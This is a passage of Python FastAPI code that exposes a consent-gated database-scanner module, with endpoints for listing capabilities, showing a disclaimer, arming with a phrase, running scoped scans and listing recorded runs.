    out = await _dispatch_local(cap, args)
    return out


class DsArmBody(BaseModel):
    phrase: str = Field(min_length=2, max_length=200)
    disclaimer_version: int = Field(default=1, ge=1)


class DsRunBody(BaseModel):
    capability: str = Field(min_length=2, max_length=40)
    token: str = Field(min_length=8, max_length=64)
    host: str | None = Field(default=None, max_length=300)
    ports: list | None = Field(default=None, max_length=64)


# The ``kind`` values this module records (see the ``_record`` calls inside the
# runners). Kept as an explicit list — they are non-mechanical (e.g. the
# ``ds_public_db_exposure`` capability records ``db_public_exposure``) — so a
# bare ``db_`` prefix filter could in theory pick up foreign rows.
_DS_KINDS = (
    "db_port_survey", "db_mysql_probe", "db_postgres_probe", "db_mssql_probe",
    "db_mongo_probe", "db_redis_probe", "db_sqlite_forensics",
    "db_dumper_audit", "db_leaked_credentials", "db_sqlite_sqli_lab",
    "db_public_exposure", "db_automatic_chain",
)


def create_router():
    from fastapi import APIRouter, HTTPException

    router = APIRouter(prefix="/api/database-scanner", tags=["database-scanner"])

    @router.get("/capabilities")
    def capabilities():
        return ds_capabilities()

    @router.get("/disclaimer")
    def disclaimer():
        return ds_disclaimer()

    @router.post("/arm")
    def arm(body: DsArmBody):
        res = ds_arm(body.phrase, body.disclaimer_version)
        if not res.get("ok"):
            raise HTTPException(400, res.get("error", "arming failed"))
        return res

    @router.post("/run")
    async def run(body: DsRunBody):
        try:
            return await ds_run(body.capability, body.token, body.host, body.ports)
        except ScopeViolation as e:
            raise HTTPException(status_code=403,
                                 detail={"error": "scope_violation", "detail": str(e)})
        except PermissionError as e:
            raise HTTPException(status_code=403,
                                 detail={"error": "consent_required", "detail": str(e)})
        except ValueError as e:
            raise HTTPException(status_code=400, detail=str(e))

    @router.get("/runs")
    async def runs(limit: int = 25):
        """List recorded database-scanner runs (all ``db_*`` kinds)."""
        from sqlalchemy import select
        limit = max(1, min(int(limit), 100))
        async with SessionLocal() as s:
            res = await s.execute(
                select(ScanResult).where(ScanResult.kind.in_(_DS_KINDS))
                .order_by(ScanResult.id.desc()).limit(limit))
            return {"runs": [r.to_dict() for r in res.scalars().all()]}

    return router
